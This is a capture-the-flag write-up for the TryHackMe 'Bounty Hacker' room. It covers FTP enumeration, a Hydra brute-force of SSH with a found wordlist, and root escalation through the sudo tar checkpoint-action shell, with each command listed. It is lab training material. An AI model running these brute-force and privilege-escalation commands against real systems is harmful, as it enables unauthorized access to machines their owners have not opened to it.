# Bounty Hacker

**Date:** 2026/12/18

## Objective
Enumerate a box from an anonymous FTP login all the way to a root shell, reading both flags. (Flags/password left out on purpose, just the method.)

## Solution

Nmap showed three open ports: 21 FTP, 22 SSH, 80 HTTP. I'd already worked the website with no luck, so this time i checked the other doors, since curl and gobuster only ever looked at port 80 while nmap saw the whole machine.
FTP let me log in as anonymous with no password. Inside were two files which i pulled down with get. task.txt was a note signed with a name at the bottom, the name inside the text was just story flavour but the signature was the actual author, so that became my username.
locks.txt turned out to be a wordlist, loads of variations of one word, basically a list of password guesses.
A username plus a password list is a login attack, so that was a job for Hydra against SSH. It failed on the name from the note's text but worked on the signature name, and i got in. cat user.txt gave the first flag.
sudo -l showed i could run tar as root with no password. Tar has a checkpoint feature that runs a command mid-archive, and if tar runs as root that command runs as root too. My first try ran without sudo so whoami still said my own user, adding sudo spawned a root shell.
cd /root then cat root.txt gave the final flag.

I really wasn't sure what to do at the tar part so i had to look it up i found GTFOBins.

```
nmap -sV -sC <IP> - Scans for open ports, -sV finds service versions, -sC runs basic scripts.
ftp <IP> - Connects to FTP, then i logged in as "anonymous" with a blank password.
get <file> - Downloads a file from the FTP server to my own machine so i can read it locally.
hydra -l <user> -P locks.txt <IP> ssh - Throws the password list at the SSH login, -l is the username, -P is the wordlist.
ssh <user>@<IP> - Logs into the box over SSH with the cracked password.
cat user.txt - Reads the first flag in the home folder.
sudo -l - Shows which commands im allowed to run as root.
sudo tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh - Runs tar as root, the checkpoint-action fires a shell, so the shell is root.
cd /root && cat root.txt - Moves into the admin-only folder and reads the final flag.
```

## Learned
- Enumerate every service, not just the obvious website.
- A note's signature is a better username guess than a name inside its text.
- A file full of one word's variations is a wordlist, feed it to Hydra.
- sudo -l is the first thing to check once you're in.
- Any binary you can sudo as root is a possible path to root (GTFOBins).

## Link
https://tryhackme.com/room/cowboyhacker
